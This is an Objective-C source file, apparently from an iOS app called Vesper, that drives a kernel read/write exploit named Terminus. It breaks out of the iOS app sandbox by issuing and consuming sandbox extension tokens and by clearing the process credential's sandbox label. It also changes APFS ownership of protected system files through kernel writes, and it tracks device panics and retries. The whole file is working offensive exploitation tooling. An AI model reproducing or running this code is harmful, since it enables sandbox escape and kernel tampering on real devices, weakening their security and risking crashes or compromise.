// TerminusBridge.m — Vesper
// Terminus bring-up, KASLR/ANE kernel R/W, and sandbox token issuance.
// Bridge structure adapted from 34306/FilzaJailed27 terminus_bridge.m (GPL-3.0).
// Terminus is Copyright the Revealer team, GPL-3.0 with exceptions.

#import "TerminusBridge.h"

#import <Foundation/Foundation.h>
#import <errno.h>
#import <fcntl.h>
#import <sys/sysctl.h>
#import <unistd.h>

#import "krw.h"
#import "sandbox_token.h"
#import "target_profile.h"

extern int64_t sandbox_extension_consume(const char *token);

static NSString *const kAttemptsFile = @".terminus_attempts";
static NSString *const kFailuresFile = @".terminus_failures";
static NSString *const kTokensFile = @".terminus_tokens";

// A run that takes the device down never reaches cleanup, so its marker
// survives into the next boot. Two such runs in a row disable the exploit
// until the user resets attempts.
static const NSInteger kMaximumPanics = 2;

// Let the system settle after boot and after an interrupted run; the
// kernel-stack groom and ANE loads are unreliable under memory pressure.
static const double kBootCooldownSeconds = 90;
static const double kRetryCooldownSeconds = 45;

static NSString *gLastStatus;
static NSString *gOwnershipError;
static void (^gLogHandler)(NSString *line);

// Terminus keeps one kernel context per process; sandbox bring-up and
// ownership changes must never overlap.
static NSLock *VSKernelLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static void VSSetOwnershipError(NSString *text) {
    @synchronized ([NSFileManager class]) {
        gOwnershipError = [text copy];
    }
}

static NSString *VSSysctlString(const char *name) {
    char value[128] = {0};
    size_t size = sizeof value - 1;
    if (sysctlbyname(name, value, &size, NULL, 0) != 0) return nil;
    return @(value);
}

static NSURL *VSStateURL(NSString *name) {
    NSURL *documents = [NSFileManager.defaultManager
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        .firstObject;
    return [documents URLByAppendingPathComponent:name];
}

// Tokens are keyed to the boot they were issued in.
static NSString *VSBootIdentity(void) {
    NSString *session = VSSysctlString("kern.bootsessionuuid");
    if (session.length) return session;
    struct timeval boot = {0};
    size_t size = sizeof boot;
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0) return nil;
    if (boot.tv_sec <= 0) return nil;
    return [NSString stringWithFormat:@"boot-%ld", (long)boot.tv_sec];
}

static void VSNote(NSString *line) {
    NSString *text = line ?: @"";
    NSLog(@"[Terminus] %@", text);
    void (^handler)(NSString *) = nil;
    @synchronized ([NSFileManager class]) {
        handler = gLogHandler;
    }
    if (handler) handler(text);
}

static void VSRecordStatus(NSString *status) {
    NSLog(@"[Vesper] %@", status);
    @synchronized ([NSFileManager class]) {
        gLastStatus = [NSString stringWithFormat:@"%@ %@: %@",
            VSSysctlString("hw.machine") ?: @"?",
            VSSysctlString("kern.osversion") ?: @"?", status];
    }
    // Plain status, readable both from the UI after a relaunch and from the
    // Files app (UIFileSharingEnabled).
    [status writeToURL:VSStateURL(@"terminus_status.txt") atomically:YES
               encoding:NSUTF8StringEncoding error:nil];
}

typedef NS_ENUM(NSInteger, VSWriteProbe) {
    VSWriteProbeWritable = 0,
    VSWriteProbeDACBlocked,
    VSWriteProbeSandboxBlocked,
    VSWriteProbeMissing,
    VSWriteProbeReadOnly,
    VSWriteProbeError,
};

// Create and immediately remove a uniquely named file in `directory`.
// Sandbox denials surface as EPERM; POSIX ownership/mode denials surface as
// EACCES. Keeping those apart tells the UI whether ownership or the sandbox
// is the blocker.
static VSWriteProbe VSProbeDirectory(NSString *directory, int *errorOut) {
    NSString *name = [NSString stringWithFormat:@".vesper_sbx_probe_%d_%u",
        getpid(), arc4random()];
    NSString *probe = [directory stringByAppendingPathComponent:name];
    errno = 0;
    int fd = open(probe.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_EXCL, 0600);
    if (fd >= 0) {
        close(fd);
        unlink(probe.fileSystemRepresentation);
        if (errorOut) *errorOut = 0;
        return VSWriteProbeWritable;
    }
    int code = errno;
    if (errorOut) *errorOut = code;
    switch (code) {
        case EPERM: return VSWriteProbeSandboxBlocked;
        case EACCES: return VSWriteProbeDACBlocked;
        case ENOENT: return VSWriteProbeMissing;
        case EROFS: return VSWriteProbeReadOnly;
        default: return VSWriteProbeError;
    }
}

static NSString *VSProbeName(VSWriteProbe probe) {
    switch (probe) {
        case VSWriteProbeWritable: return @"writable";
        case VSWriteProbeDACBlocked: return @"dac-blocked";
        case VSWriteProbeSandboxBlocked: return @"sandbox-blocked";
        case VSWriteProbeMissing: return @"missing";
        case VSWriteProbeReadOnly: return @"read-only-fs";
        default: return @"error";
    }
}

static NSArray<NSString *> *VSSandboxProbePaths(void) {
    return @[@"/private/var/mobile",
             @"/private/var/MobileDevice",
             @"/private/var/MobileDevice/ProvisioningProfiles"];
}

static NSString *VSSandboxProbeSummary(void) {
    NSMutableArray<NSString *> *parts = [NSMutableArray array];
    for (NSString *path in VSSandboxProbePaths()) {
        int code = 0;
        VSWriteProbe probe = VSProbeDirectory(path, &code);
        NSString *detail = probe == VSWriteProbeWritable ? @"" :
            [NSString stringWithFormat:@"(errno %d)", code];
        [parts addObject:[NSString stringWithFormat:@"%@=%@%@", path,
            VSProbeName(probe), detail]];
    }
    return [parts componentsJoinedByString:@"; "];
}

// Sandbox access is only trusted when a write outside the container succeeds
// AND the protected MobileDevice path is not sandbox-blocked (EPERM). DAC
// denials (EACCES) are expected before ownership and are handled by the APFS
// ownership helper.
static BOOL VSSandboxAllowsProtectedWrites(void) {
    if (VSProbeDirectory(@"/private/var/mobile", NULL) !=
        VSWriteProbeWritable) {
        return NO;
    }
    for (NSString *path in VSSandboxProbePaths()) {
        if ([path isEqual:@"/private/var/mobile"]) continue;
        if (VSProbeDirectory(path, NULL) == VSWriteProbeSandboxBlocked) {
            return NO;
        }
    }
    return YES;
}

static BOOL VSConsumeTokens(NSDictionary<NSString *, NSString *> *tokens) {
    // After krw_sandbox_drop the cred label has no sandbox; consuming an
    // extension at that point is unnecessary and must not be attempted.
    if (VSSandboxAllowsProtectedWrites()) {
        VSNote(@"Sandbox is already dropped for this process; token consumption skipped.");
        return YES;
    }
    if (![tokens isKindOfClass:NSDictionary.class] || !tokens.count) return NO;
    BOOL any = NO;
    for (NSString *path in tokens) {
        NSString *token = tokens[path];
        if (![token isKindOfClass:NSString.class] || !token.length) continue;
        int64_t handle = sandbox_extension_consume(token.UTF8String);
        NSLog(@"[Terminus] consume %@ -> handle %lld", path, (long long)handle);
        any = any || handle >= 0;
    }
    BOOL allowed = VSSandboxAllowsProtectedWrites();
    VSNote([NSString stringWithFormat:@"Sandbox probes after token consume: %@",
        VSSandboxProbeSummary()]);
    return any && allowed;
}

static double VSSecondsSinceBoot(void) {
    struct timeval boot = {0};
    size_t size = sizeof boot;
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0 ||
        boot.tv_sec <= 0) {
        return 1e9;
    }
    return NSDate.date.timeIntervalSince1970 - (double)boot.tv_sec;
}

static void VSRemoveStateFile(NSString *name) {
    [NSFileManager.defaultManager removeItemAtURL:VSStateURL(name) error:nil];
}

// Build identity of the attempt counter; an app update starts clean.
static NSString *VSAttemptStamp(void) {
    NSString *stamp = @(__DATE__ "_" __TIME__);
    return [stamp stringByReplacingOccurrencesOfString:@" " withString:@"_"];
}

static NSString *VSBootTag(void) {
    return [VSBootIdentity() ?: @"-"
        stringByReplacingOccurrencesOfString:@" " withString:@"_"];
}

// Version/build identity of the token cache; an app update invalidates it.
static NSString *VSAppBuildTag(void) {
    NSBundle *bundle = NSBundle.mainBundle;
    NSString *shortVersion =
        [bundle objectForInfoDictionaryKey:@"CFBundleShortVersionString"] ?: @"?";
    NSString *build =
        [bundle objectForInfoDictionaryKey:@"CFBundleVersion"] ?: @"?";
    return [NSString stringWithFormat:@"%@(%@)", shortVersion, build];
}

// A cache file is only usable when it was issued in this boot, by this
// compiled build, for this app version. Anything else is stale and ignored.
static NSDictionary<NSString *, NSString *> *VSCachedTokensForThisBuild(
    NSDictionary *cache) {
    NSString *boot = VSBootIdentity();
    NSDictionary<NSString *, NSString *> *tokens =
        (NSDictionary<NSString *, NSString *> *)cache[@"tokens"];
    if (!boot.length || !cache || ![cache[@"boot"] isEqual:boot]) return nil;
    if (![cache[@"stamp"] isEqual:VSAttemptStamp()]) return nil;
    if (![cache[@"build"] isEqual:VSAppBuildTag()]) return nil;
    if (![tokens isKindOfClass:NSDictionary.class] || !tokens.count) return nil;
    return tokens;
}

// Count of runs that were armed for this build and whose boot never reached
// cleanup: each one is a run that panicked or was killed mid-exploit.
static NSInteger VSInterruptedRunCount(void) {
    NSString *raw = [[NSString
        stringWithContentsOfURL:VSStateURL(kAttemptsFile)
                       encoding:NSUTF8StringEncoding error:nil]
        stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    NSArray<NSString *> *saved = [raw componentsSeparatedByString:@" "];
    if (saved.count != 3 || ![saved[1] isEqual:VSAttemptStamp()]) return 0;
    return saved[0].integerValue + ([saved[2] isEqual:VSBootTag()] ? 0 : 1);
}

NSInteger vesper_interrupted_run_count(void) {
    return VSInterruptedRunCount();
}

bool vesper_attempts_blocked(void) {
    return VSInterruptedRunCount() >= kMaximumPanics;
}

NSString *vesper_persisted_status(void) {
    NSString *text = [[NSString
        stringWithContentsOfURL:VSStateURL(@"terminus_status.txt")
                       encoding:NSUTF8StringEncoding error:nil]
        stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    return text.length ? text : nil;
}

// Consecutive failed runs of this build; a success clears it.
static NSInteger VSNoteFailure(BOOL failed) {
    NSURL *url = VSStateURL(kFailuresFile);
    if (!failed) {
        [NSFileManager.defaultManager removeItemAtURL:url error:nil];
        return 0;
    }
    NSInteger count = [[NSString stringWithContentsOfURL:url
        encoding:NSUTF8StringEncoding error:nil] integerValue] + 1;
    [[NSString stringWithFormat:@"%ld\n", (long)count] writeToURL:url
        atomically:YES encoding:NSUTF8StringEncoding error:nil];
    return count;
}

bool vesper_build_supported(void) {
    NSString *machine = VSSysctlString("hw.machine");
    NSString *build = VSSysctlString("kern.osversion");
    if (![machine hasPrefix:@"iPhone"] && ![machine hasPrefix:@"iPad"]) {
        return false;
    }
    if (!([build hasPrefix:@"24A"] || [build hasPrefix:@"24B"])) return false;
    // Release builds end in a digit; beta suffixes end in a lowercase letter.
    unichar last = build.length ? [build characterAtIndex:build.length - 1] : 0;
    if (last >= 'a' && last <= 'z') return false;
    return true;
}

bool vesper_profile_is_static(void) {
    NSString *machine = VSSysctlString("hw.machine");
    NSString *build = VSSysctlString("kern.osversion");
    if (!machine.length || !build.length) return false;
    return KRWTargetProfileFind(machine, build) != NULL;
}

NSString *vesper_target_summary(void) {
    NSString *machine = VSSysctlString("hw.machine") ?: @"?";
    NSString *build = VSSysctlString("kern.osversion") ?: @"?";
    const KRWTargetProfile *profile = KRWTargetProfileFind(machine, build);
    if (profile) {
        NSString *name = KRWTargetProfileName(profile) ?: machine.lowercaseString;
        return [NSString stringWithFormat:@"%@ · built-in", name];
    }
    if (!vesper_build_supported()) {
        return [NSString stringWithFormat:@"%@ %@ · unsupported", machine, build];
    }
    return [NSString stringWithFormat:@"%@-%@ · KPF auto", machine.lowercaseString, build];
}

void vesper_set_log_handler(void (^handler)(NSString *line)) {
    @synchronized ([NSFileManager class]) {
        gLogHandler = handler ? [handler copy] : nil;
    }
}

bool vesper_tokens_cached_for_boot(void) {
    NSDictionary *cache =
        [NSDictionary dictionaryWithContentsOfURL:VSStateURL(kTokensFile)];
    return VSCachedTokensForThisBuild(cache) != nil;
}

bool vesper_consume_cached_tokens(void) {
    NSDictionary *cache =
        [NSDictionary dictionaryWithContentsOfURL:VSStateURL(kTokensFile)];
    NSDictionary<NSString *, NSString *> *tokens =
        VSCachedTokensForThisBuild(cache);
    if (!tokens) {
        if (cache) VSRemoveStateFile(kTokensFile);
        return false;
    }
    BOOL escaped = VSConsumeTokens(tokens);
    if (escaped) {
        VSRecordStatus(@"OK: cached sandbox tokens consumed");
    } else {
        VSNote([NSString stringWithFormat:
            @"Cached sandbox tokens do not cover protected paths; invalidating cache (%@).",
            VSSandboxProbeSummary()]);
        VSRemoveStateFile(kTokensFile);
    }
    return escaped;
}

static int VSSandboxEscapeLocked(void) {
    @autoreleasepool {
        NSURL *attemptsURL = VSStateURL(kAttemptsFile);
        NSString *stamp = VSAttemptStamp();
        NSString *bootTag = VSBootTag();
        NSInteger panics = VSInterruptedRunCount();
        if (panics >= kMaximumPanics) {
            NSString *message = [NSString stringWithFormat:
                @"Disabled: the device restarted during the exploit %ld times "
                @"in a row. Tap Reset attempts, reboot, wait two minutes, then retry.",
                (long)panics];
            VSRecordStatus(message);
            return -10;
        }
        void (^arm)(BOOL) = ^(BOOL armed) {
            if (armed) {
                [[NSString stringWithFormat:@"%ld %@ %@\n", (long)panics,
                    stamp, bootTag] writeToURL:attemptsURL atomically:YES
                    encoding:NSUTF8StringEncoding error:nil];
            } else {
                [NSFileManager.defaultManager removeItemAtURL:attemptsURL
                                                        error:nil];
            }
        };

        NSDate *lastStart = [[NSFileManager.defaultManager
            attributesOfItemAtPath:attemptsURL.path error:nil]
            fileModificationDate];
        double sinceLast = lastStart ? -lastStart.timeIntervalSinceNow : 1e9;
        if (sinceLast >= 0 && sinceLast < kRetryCooldownSeconds) {
            double wait = kRetryCooldownSeconds - sinceLast;
            VSNote([NSString stringWithFormat:
                @"Previous run did not finish; waiting %.0f s for memory to settle.",
                wait]);
            usleep((useconds_t)(wait * 1e6));
        }
        double sinceBoot = VSSecondsSinceBoot();
        if (sinceBoot < kBootCooldownSeconds) {
            double wait = kBootCooldownSeconds - sinceBoot;
            VSNote([NSString stringWithFormat:
                @"%.0f s since boot; waiting %.0f s for the system to settle.",
                sinceBoot, wait]);
            usleep((useconds_t)(wait * 1e6));
        }
        arm(YES);

        // Closing the app during the kernelcache download is not a crash:
        // the panic counter is off for exactly that phase.
        krw_log_block_t logger = ^(NSString *line) {
            VSNote(line);
            if ([line containsString:@"KASLR KERNELCACHE downloading"]) {
                arm(NO);
            } else if ([line containsString:@"KASLR KERNELCACHE downloaded"] ||
                       [line containsString:@"KASLR KERNELCACHE download failed"]) {
                arm(YES);
            }
        };

        VSNote([NSString stringWithFormat:@"Bringing up Terminus for %@ %@…",
            VSSysctlString("hw.machine") ?: @"?",
            VSSysctlString("kern.osversion") ?: @"?"]);
        int status = krw_init(logger);
        if (status == KRWStatusSlideStaged) status = krw_init(logger);
        if (status != KRWStatusOK) {
            NSString *reason = krw_last_error() ?: @"";
            BOOL retryable = !reason.length ||
                (![reason hasPrefix:@"KPF:"] &&
                 ![reason containsString:@"kernelcache"]);
            NSString *hint = @"";
            if (VSNoteFailure(retryable) >= 2) {
                hint = @" Reboot, wait about two minutes after unlocking, then retry.";
            }
            VSRecordStatus([NSString stringWithFormat:
                @"Terminus init failed (%d): %@%@", status, reason, hint]);
            VSRemoveStateFile(kAttemptsFile);
            return -1;
        }

        NSString *failure = nil;
        NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(
            @[@"/", @"/private/var"], logger, &failure);
        // The process-lifetime bypass: NULL the cred label's sandbox pointer
        // after the patched extension handle has been released. If this
        // succeeds no extension consume/release may run afterwards.
        NSString *dropFailure = nil;
        BOOL dropped = krw_sandbox_drop(logger, &dropFailure);
        int closed = krw_deinit();
        VSNote([NSString stringWithFormat:@"krw_deinit=%d", closed]);
        VSRemoveStateFile(kAttemptsFile);
        if (!tokens.count && !dropped) {
            NSInteger failures = VSNoteFailure(YES);
            NSString *hint = failures >= 2
                ? @" Reboot, wait about two minutes after unlocking, then retry."
                : @"";
            NSString *why = failure ?: dropFailure ?: @"unknown";
            if (failure && dropFailure) {
                why = [NSString stringWithFormat:@"tokens: %@; sandbox drop: %@",
                    failure, dropFailure];
            }
            VSRecordStatus([NSString stringWithFormat:@"No sandbox bypass: %@%@",
                why, hint]);
            return -2;
        }

        NSString *boot = VSBootIdentity();
        if (boot.length && tokens.count) {
            [@{@"boot": boot, @"tokens": tokens,
               @"stamp": VSAttemptStamp(), @"build": VSAppBuildTag()}
                writeToURL:VSStateURL(kTokensFile) atomically:YES];
        }
        BOOL escaped = VSConsumeTokens(tokens);
        VSNoteFailure(!escaped);
        if (!escaped) VSRemoveStateFile(kTokensFile);
        NSString *probe = VSSandboxProbeSummary();
        VSNote([NSString stringWithFormat:@"Sandbox probes: %@", probe]);
        if (escaped) {
            VSRecordStatus([NSString stringWithFormat:
                @"OK: %@; protected write probes: %@",
                dropped ? @"process sandbox dropped" : @"sandbox tokens consumed",
                probe]);
        } else {
            VSRecordStatus([NSString stringWithFormat:
                @"Sandbox bypass failed (drop=%@ tokens=%lu): %@",
                dropped ? @"yes" : @"no", (unsigned long)tokens.count, probe]);
        }
        return escaped ? 0 : -3;
    }
}

int vesper_sandbox_escape(void) {
    [VSKernelLock() lock];
    int result = VSSandboxEscapeLocked();
    [VSKernelLock() unlock];
    return result;
}

// MARK: - APFS ownership (root/immutable system files)

NSString *vesper_ownership_error(void) {
    @synchronized ([NSFileManager class]) {
        return [gOwnershipError copy] ?: @"";
    }
}

bool vesper_ownership_guard_tripped(void) {
    NSString *saved = [[NSString
        stringWithContentsOfURL:VSStateURL(@".terminus_own_attempt")
                       encoding:NSUTF8StringEncoding error:nil]
        stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
    return saved.length > 0 && ![saved isEqualToString:VSBootTag()];
}

void vesper_reset_ownership_guard(void) {
    VSRemoveStateFile(@".terminus_own_attempt");
    VSSetOwnershipError(nil);
}

// Ownership changes write to kernel heap objects. If the device goes down
// during one, the marker survives into the next boot and ownership changes
// stay off until the user resets attempts (or deletes the marker file).
int vesper_take_ownership(NSArray<NSString *> *paths) {
    if (![paths isKindOfClass:NSArray.class] || !paths.count) return 0;
    if (!vesper_build_supported()) {
        NSString *message =
            @"Ownership changes require a supported arm64e iOS 27.0–27.2.1 release build.";
        VSSetOwnershipError(message);
        VSNote(message);
        return -1;
    }
    [VSKernelLock() lock];
    int result = -1;
    @autoreleasepool {
        NSURL *markerURL = VSStateURL(@".terminus_own_attempt");
        NSString *bootTag = VSBootTag();
        NSString *saved = [[NSString stringWithContentsOfURL:markerURL
            encoding:NSUTF8StringEncoding error:nil]
            stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (saved.length && ![saved isEqualToString:bootTag]) {
            NSString *message =
                @"Ownership changes are paused: the device restarted during "
                @"an ownership change. Tap Reset attempts (or delete "
                @"Documents/.terminus_own_attempt) to enable them again.";
            VSSetOwnershipError(message);
            VSNote(message);
            [VSKernelLock() unlock];
            return -1;
        }
        krw_log_block_t logger = ^(NSString *line) {
            VSNote(line);
        };
        // Bring-up can download/parse the kernelcache and take a while. Only
        // arm the restart marker once kernel R/W is ready, right before the
        // APFS inode writes; a kill during bring-up must not look like a
        // mid-write panic and pause ownership on the next boot.
        int status = krw_init(logger);
        if (status == KRWStatusSlideStaged) status = krw_init(logger);
        if (status == KRWStatusOK) {
            BOOL marked = [bootTag writeToURL:markerURL atomically:YES
                                     encoding:NSUTF8StringEncoding error:nil];
            if (!marked) {
                NSString *message = @"Could not arm the ownership restart guard; no files were changed.";
                VSSetOwnershipError(message);
                VSNote(message);
                int closed = krw_deinit();
                VSNote([NSString stringWithFormat:@"krw_deinit=%d", closed]);
                [VSKernelLock() unlock];
                return -1;
            }
            NSString *failure = nil;
            NSArray<NSString *> *changed = krw_apfs_take_ownership(
                paths, getuid(), (gid_t)-1, logger, &failure);
            int closed = krw_deinit();
            [NSFileManager.defaultManager removeItemAtURL:markerURL error:nil];
            VSNote([NSString stringWithFormat:
                @"ownership: %lu of %lu path(s) changed, krw_deinit=%d%@",
                (unsigned long)changed.count, (unsigned long)paths.count,
                closed, failure ? [@", " stringByAppendingString:failure] : @""]);
            if (changed.count) {
                // Record of what was changed, so it can be put back by hand.
                NSURL *journalURL = VSStateURL(@"terminus_owned.txt");
                NSMutableString *journal = [([NSString
                    stringWithContentsOfURL:journalURL
                    encoding:NSUTF8StringEncoding error:nil] ?: @"")
                    mutableCopy];
                for (NSString *path in changed) {
                    [journal appendFormat:@"%@ %@\n", NSDate.date, path];
                }
                [journal writeToURL:journalURL atomically:YES
                           encoding:NSUTF8StringEncoding error:nil];
            }
            if (failure) {
                VSSetOwnershipError(failure);
            } else {
                VSSetOwnershipError(nil);
            }
            result = failure && !changed.count ? -1 : (int)changed.count;
        } else {
            NSString *message = [NSString stringWithFormat:
                @"krw_init failed (%d) for ownership: %@", status,
                krw_last_error() ?: @"unknown error"];
            VSSetOwnershipError(message);
            VSNote(message);
        }
    }
    [VSKernelLock() unlock];
    return result;
}

NSString *vesper_last_status(void) {
    @synchronized ([NSFileManager class]) {
        return gLastStatus.length ? gLastStatus : @"Access not prepared.";
    }
}

bool vesper_has_sandbox_access(void) {
    return VSSandboxAllowsProtectedWrites();
}

NSString *vesper_sandbox_probe_summary(void) {
    return VSSandboxProbeSummary();
}

void vesper_reset_attempts(void) {
    VSRemoveStateFile(kAttemptsFile);
    VSRemoveStateFile(kFailuresFile);
    VSRecordStatus(@"Attempt counters reset");
}
